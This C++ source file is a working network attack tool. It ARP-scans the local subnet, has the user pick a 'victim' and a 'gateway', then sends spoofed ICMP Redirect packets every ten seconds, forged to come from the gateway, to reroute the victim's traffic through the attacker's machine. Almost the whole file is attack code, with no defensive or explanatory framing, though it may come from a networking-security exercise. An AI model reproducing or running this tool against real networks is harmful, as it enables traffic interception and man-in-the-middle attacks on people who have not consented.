#include <iostream>
#include <cstring>
#include <vector>
#include <iomanip>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netinet/if_ether.h>
#include <linux/if_packet.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <ctime> 

using namespace std;

// 儲存設備資訊的結構
struct Device {
    string ip;
    string mac;
    unsigned char ip_bytes[4];
    unsigned char mac_bytes[6];
};

string macToString(unsigned char* mac) {
    char buf[20];
    snprintf(buf, sizeof(buf), "%02x:%02x:%02x:%02x:%02x:%02x",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return string(buf);
}

string ipToString(unsigned char* ip) {
    char buf[20];
    snprintf(buf, sizeof(buf), "%d.%d.%d.%d", ip[0], ip[1], ip[2], ip[3]);
    return string(buf);
}

// 計算 Checksum
unsigned short checksum(void *b, int len) {
    unsigned short *buf = (unsigned short *)b;
    unsigned int sum = 0;
    unsigned short result;

    for ( sum = 0; len > 1; len -= 2 )
        sum += *buf++;
    if ( len == 1 )
        sum += *(unsigned char *)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    result = ~sum;
    return result;
}

int main(int argc, char* argv[]) {
    if (argc != 3) {
        cerr << "Usage: " << argv[0] << " <address> <interface>" << endl;
        return 1;
    }

    const char* target_address = argv[1];
    const char* if_name = argv[2];

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 0) {
        perror("Socket creation failed");
        return 1;
    }

    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, if_name, IFNAMSIZ - 1);

    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) return 1;
    int ifindex = ifr.ifr_ifindex;

    if (ioctl(sock, SIOCGIFHWADDR, &ifr) < 0) return 1;
    unsigned char local_mac[6];
    memcpy(local_mac, ifr.ifr_hwaddr.sa_data, 6);

    if (ioctl(sock, SIOCGIFADDR, &ifr) < 0) return 1;
    unsigned char local_ip[4];
    memcpy(local_ip, &((struct sockaddr_in*)&ifr.ifr_addr)->sin_addr.s_addr, 4);

    if (ioctl(sock, SIOCGIFNETMASK, &ifr) < 0) return 1;
    unsigned char netmask[4];
    memcpy(netmask, &((struct sockaddr_in*)&ifr.ifr_netmask)->sin_addr.s_addr, 4);

    unsigned char network_ip[4];
    for(int i = 0; i < 4; i++) network_ip[i] = local_ip[i] & netmask[i];

    struct timeval tv;
    tv.tv_sec = 0;
    tv.tv_usec = 100000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&tv, sizeof(tv));

    struct sockaddr_ll saddr;
    memset(&saddr, 0, sizeof(saddr));
    saddr.sll_family = AF_PACKET;
    saddr.sll_ifindex = ifindex;
    saddr.sll_halen = ETH_ALEN;

    unsigned char buffer[ETH_FRAME_LEN];
    struct ether_header* eth = (struct ether_header*)buffer;
    struct ether_arp* arp = (struct ether_arp*)(buffer + sizeof(struct ether_header));

    cout << "Scanning for devices (please wait 2 seconds)..." << endl;

    for (int i = 1; i < 255; ++i) {
        if (i == local_ip[3]) continue;

        memset(buffer, 0, ETH_FRAME_LEN);

        memset(eth->ether_dhost, 0xff, ETH_ALEN);
        memcpy(eth->ether_shost, local_mac, ETH_ALEN);
        eth->ether_type = htons(ETH_P_ARP);

        arp->arp_hrd = htons(ARPHRD_ETHER);
        arp->arp_pro = htons(ETH_P_IP);
        arp->arp_hln = ETH_ALEN;
        arp->arp_pln = 4;
        arp->arp_op = htons(ARPOP_REQUEST);

        memcpy(arp->arp_sha, local_mac, ETH_ALEN);
        memcpy(arp->arp_spa, local_ip, 4);
        memset(arp->arp_tha, 0x00, ETH_ALEN);

        unsigned char target_ip_arr[4] = {network_ip[0], network_ip[1], network_ip[2], (unsigned char)i};
        memcpy(arp->arp_tpa, target_ip_arr, 4);

        sendto(sock, buffer, sizeof(struct ether_header) + sizeof(struct ether_arp), 0,
                (struct sockaddr*)&saddr, sizeof(saddr));
    }

    vector<Device> devices;

    time_t start_scan = time(NULL);
    while (time(NULL) - start_scan < 2) {
        unsigned char recv_buf[ETH_FRAME_LEN];
        struct sockaddr_ll raddr;
        socklen_t raddr_len = sizeof(raddr);

        int n = recvfrom(sock, recv_buf, ETH_FRAME_LEN, 0, (struct sockaddr*)&raddr, &raddr_len);
        if (n <= 0) continue;

        struct ether_header* recv_eth = (struct ether_header*)recv_buf;
        if (ntohs(recv_eth->ether_type) == ETH_P_ARP) {
            struct ether_arp* recv_arp = (struct ether_arp*)(recv_buf + sizeof(struct ether_header));

            if (ntohs(recv_arp->arp_op) == ARPOP_REPLY &&
                 memcmp(recv_arp->arp_tpa, local_ip, 4) == 0) {

                Device dev;
                dev.ip = ipToString(recv_arp->arp_spa);
                dev.mac = macToString(recv_arp->arp_sha);
                memcpy(dev.ip_bytes, recv_arp->arp_spa, 4);
                memcpy(dev.mac_bytes, recv_arp->arp_sha, 6);

                bool exists = false;
                for (const auto& d : devices) {
                    if (d.ip == dev.ip) { exists = true; break; }
                }
                if (!exists) devices.push_back(dev);
            }
        }
    }

    cout << "\nAvailable devices\n";
    cout << left << setw(7) << "Index" << " | " << setw(15) << "IP" << " | " << "MAC" << "\n";
    for (size_t i = 0; i < devices.size(); ++i) {
        cout << left << setw(7) << i << " | " << setw(15) << devices[i].ip << " | " << devices[i].mac << "\n";
    }

    int victim_idx, gw_idx;
    cout << "\nSelect Victim IP index: ";
    cin >> victim_idx;
    cout << "Select Gateway IP index: ";
    cin >> gw_idx;

    if (victim_idx < 0 || victim_idx >= (int)devices.size() ||
        gw_idx < 0 || gw_idx >= (int)devices.size()) {
        cerr << "Invalid index selected." << endl;
        close(sock);
        return 1;
    }

    cout << "Victim IP: " << devices[victim_idx].ip
         << ", Gateway IP: " << devices[gw_idx].ip
         << ", Attacker IP: " << ipToString(local_ip) << endl;

    memset(buffer, 0, ETH_FRAME_LEN);

    memcpy(eth->ether_dhost, devices[victim_idx].mac_bytes, ETH_ALEN);
    memcpy(eth->ether_shost, local_mac, ETH_ALEN);
    eth->ether_type = htons(ETH_P_IP);

    struct iphdr *iph = (struct iphdr *)(buffer + sizeof(struct ether_header));
    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = htons(sizeof(struct iphdr) + 8 + sizeof(struct iphdr) + 8);
    iph->id = htons(54321);
    iph->frag_off = 0;
    iph->ttl = 255;
    iph->protocol = IPPROTO_ICMP;
    iph->check = 0;
    memcpy(&iph->saddr, devices[gw_idx].ip_bytes, 4);
    memcpy(&iph->daddr, devices[victim_idx].ip_bytes, 4);
    iph->check = checksum(iph, sizeof(struct iphdr));

    struct icmphdr *icmph = (struct icmphdr *)(buffer + sizeof(struct ether_header) + sizeof(struct iphdr));
    icmph->type = ICMP_REDIRECT;
    icmph->code = ICMP_REDIR_HOST;
    icmph->checksum = 0;
    memcpy(&icmph->un.gateway, local_ip, 4);

    struct iphdr *inner_iph = (struct iphdr *)(buffer + sizeof(struct ether_header) + sizeof(struct iphdr) + 8);
    inner_iph->ihl = 5;
    inner_iph->version = 4;
    inner_iph->tos = 0;
    inner_iph->tot_len = htons(sizeof(struct iphdr) + 8);
    inner_iph->id = htons(12345);
    inner_iph->frag_off = 0;
    inner_iph->ttl = 64;
    inner_iph->protocol = IPPROTO_ICMP;
    inner_iph->check = 0;
    memcpy(&inner_iph->saddr, devices[victim_idx].ip_bytes, 4);
    inet_pton(AF_INET, target_address, &inner_iph->daddr);
    inner_iph->check = checksum(inner_iph, sizeof(struct iphdr));

    unsigned char *inner_data = buffer + sizeof(struct ether_header) + sizeof(struct iphdr) + 8 + sizeof(struct iphdr);
    memset(inner_data, 0, 8);
    inner_data[2] = 0xff;
    inner_data[3] = 0xff;

    icmph->checksum = checksum(icmph, 8 + sizeof(struct iphdr) + 8);

    memcpy(saddr.sll_addr, devices[victim_idx].mac_bytes, ETH_ALEN);

    cout << "\nStarting periodic ICMP Redirect (every 10 seconds). Press Ctrl+C to stop." << endl;

    while (true) {
        if (sendto(sock, buffer, sizeof(struct ether_header) + ntohs(iph->tot_len), 0,
                   (struct sockaddr*)&saddr, sizeof(saddr)) < 0) {
            perror("Failed to send ICMP Redirect");
            break;
        } else {
            time_t now = time(0);
            char* dt = ctime(&now);
            dt[strlen(dt) - 1] = '\0'; 
            cout << "[" << dt << "] ICMP Redirect packet sent to " << devices[victim_idx].ip << " successfully!" << endl;
        }
        
        sleep(10);
    }

    close(sock);
    return 0;
}
